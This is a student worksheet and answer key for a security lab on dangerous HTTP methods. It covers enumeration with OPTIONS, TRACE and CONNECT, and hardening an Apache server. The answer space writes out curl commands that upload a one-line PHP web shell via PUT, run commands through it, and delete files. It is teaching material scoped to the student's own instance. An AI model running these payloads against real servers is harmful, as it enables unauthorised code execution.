# Dangerous HTTP Methods — Student Worksheet

**NullTack** · Author: Anmar (AnmaR) · Scored out of **100**

Student: ____________________   Date: __________   Your `<TARGET_IP>`: ____________

> Attack only your own instance (loopback / private LAN). Record every command and its full response.

| # | Task | Marks |
|---|---|---|
| 1 | Enumerate enabled methods (OPTIONS + Nmap `http-methods`). Record the `Allow` header. | 15 |
| 2 | Upload a PHP web shell via PUT, then achieve RCE. Capture `whoami` + a listing. | 30 |
| 3 | Create a file, then remove it with DELETE. Show both responses. | 20 |
| 4 | Send TRACE with a custom header + cookie; confirm the echo. Explain the XST risk. | 15 |
| 5 | Probe CONNECT; explain why an open proxy is a network-wide risk. | 10 |
| 6 | Repeat Tasks 2–4 against `hardened/` and paste the 405 responses + the fixing config. | 10 |
| | **Total** | **100** |

### Answer space
- **Task 1 — Allow header:** `curl -i -X OPTIONS http://<TARGET_IP>/nulltack-http-methods-lab/api.php/test`
- **Task 2 — PUT shell + RCE:** `curl -X PUT --data '<?php echo shell_exec($_GET["c"]); ?>' .../api.php/shell.php` then `.../uploads/shell.php?c=whoami`
- **Task 3 — DELETE:** `curl -i -X DELETE .../api.php/report.txt`
- **Task 4 — TRACE/XST:** `curl -i -X TRACE -H "X-Secret: xst" .../api.php/`
- **Task 5 — CONNECT reasoning:** ____________________
- **Task 6 — Fixing config:** `<LimitExcept GET POST> Require all denied </LimitExcept>` · `TraceEnable off`

---
© 2026 NullTack — nulltack.com · For authorised use only.
